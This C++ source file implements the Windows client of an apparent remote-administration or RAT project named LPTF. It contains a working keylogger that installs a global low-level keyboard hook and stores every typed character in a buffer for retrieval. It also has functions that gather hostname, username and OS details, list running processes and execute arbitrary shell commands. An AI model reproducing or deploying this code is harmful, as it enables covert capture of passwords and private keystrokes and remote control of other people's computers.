#ifdef _WIN32

#include "LPTF_Client_Windows.hpp"
#include <windows.h>
#include <tlhelp32.h>
#include <lmcons.h>
#include <string>

static HHOOK       _hook   = nullptr;
static std::string _keylogBuffer = "";

// static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
// {
//     if (nCode >= 0 && wParam == WM_KEYDOWN) {
//         KBDLLHOOKSTRUCT* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
//         _keylogBuffer += "[" + std::to_string(kb->vkCode) + "]";
//     }
//     return CallNextHookEx(_hook, nCode, wParam, lParam);
// }


static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        DWORD vkCode = kb->vkCode;

        BYTE keyState[256];
        GetKeyboardState(keyState);

        WCHAR buffer[5] = {0};
        int result = ToUnicode(vkCode, kb->scanCode,
                               keyState, buffer, 4, 0);

        if (result > 0) {
            
            char charBuf[8] = {0};
            WideCharToMultiByte(CP_UTF8, 0, buffer, result,
                                charBuf, sizeof(charBuf), NULL, NULL);
            _keylogBuffer += std::string(charBuf);
        } else {
            switch (vkCode) {
                case VK_RETURN:  _keylogBuffer += "[ENTER]\n"; break;
                case VK_SPACE:   _keylogBuffer += " ";         break;
                case VK_BACK:    _keylogBuffer += "[BACK]";    break;
                case VK_TAB:     _keylogBuffer += "[TAB]";     break;
                case VK_SHIFT:   break;
                case VK_LSHIFT:  break;  // ← 160
                case VK_RSHIFT:  break;  // ← 161
                case VK_CONTROL: break;
                case VK_LCONTROL: break; // ← 162
                case VK_RCONTROL: break; // ← 163
                case VK_MENU:    break;
                case VK_LMENU:   break;  // ← Alt
                case VK_RMENU:   break;
                case VK_CAPITAL: break;
                case VK_ESCAPE:  _keylogBuffer += "[ESC]"; break;
                case VK_DELETE:  _keylogBuffer += "[DEL]"; break;
                case VK_LEFT:    break;
                case VK_RIGHT:   break;
                case VK_UP:      break;
                case VK_DOWN:    break;
                case VK_OEM_PERIOD: _keylogBuffer += "."; break;  
                case VK_OEM_COMMA:  _keylogBuffer += ","; break;
                case VK_OEM_MINUS:  _keylogBuffer += "-"; break;  
                case VK_OEM_PLUS:   _keylogBuffer += "+"; break; 
                case VK_OEM_1:      _keylogBuffer += ";"; break; 
                case VK_OEM_2:      _keylogBuffer += "/"; break;  
                case VK_OEM_7:      _keylogBuffer += "'"; break; 
                default:
                    
                    if (vkCode < 200)
                        _keylogBuffer += "[" + std::to_string(vkCode) + "]";
                    break;
            }
        }
    }
    return CallNextHookEx(_hook, nCode, wParam, lParam);
}

LPTF_Client_Windows::LPTF_Client_Windows()
    : _keylogging(false)
{}

LPTF_Client_Windows::LPTF_Client_Windows(const LPTF_Client_Windows& other)
    : _keylogging(other._keylogging)
{}

LPTF_Client_Windows& LPTF_Client_Windows::operator=(const LPTF_Client_Windows& other)
{
    if (this != &other)
        _keylogging = other._keylogging;
    return *this;
}

LPTF_Client_Windows::~LPTF_Client_Windows()
{
    if (_keylogging)
        stopKeylog();
}

std::string LPTF_Client_Windows::getSysInfo()
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname));

    char username[UNLEN + 1];
    DWORD len = UNLEN + 1;
    GetUserNameA(username, &len);

    OSVERSIONINFOA osInfo;
    osInfo.dwOSVersionInfoSize = sizeof(osInfo);
    GetVersionExA(&osInfo);

    return "Hostname : " + std::string(hostname) + "\n"
         + "Username : " + std::string(username) + "\n"
         + "OS       : Windows "
         + std::to_string(osInfo.dwMajorVersion) + "."
         + std::to_string(osInfo.dwMinorVersion);
}

std::string LPTF_Client_Windows::getProcessList()
{
    std::string result;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return "Erreur snapshot";

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    if (Process32First(snapshot, &pe)) {
        do {
            result += std::to_string(pe.th32ProcessID)
                   + " - " + pe.szExeFile + "\n";
        } while (Process32Next(snapshot, &pe));
    }
    CloseHandle(snapshot);
    return result;
}

std::string LPTF_Client_Windows::execCommand(const std::string& cmd)
{
    std::string result;
    char        buffer[256];
    FILE*       pipe = _popen(cmd.c_str(), "r");
    if (!pipe)
        return "Erreur execution";
    while (fgets(buffer, sizeof(buffer), pipe))
        result += buffer;
    _pclose(pipe);
    return result;
}

void LPTF_Client_Windows::startKeylog()
{
    _keylogging   = true;
    _keylogBuffer = "";
    _hook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
}

void LPTF_Client_Windows::stopKeylog()
{
    _keylogging = false;
    if (_hook) {
        UnhookWindowsHookEx(_hook);
        _hook = nullptr;
    }
}

std::string LPTF_Client_Windows::getKeylogBuffer()
{
    std::string tmp = _keylogBuffer;
    _keylogBuffer   = "";
    return tmp;
}

bool LPTF_Client_Windows::isKeylogging() const
{
    return _keylogging;
}

#endif // _WIN32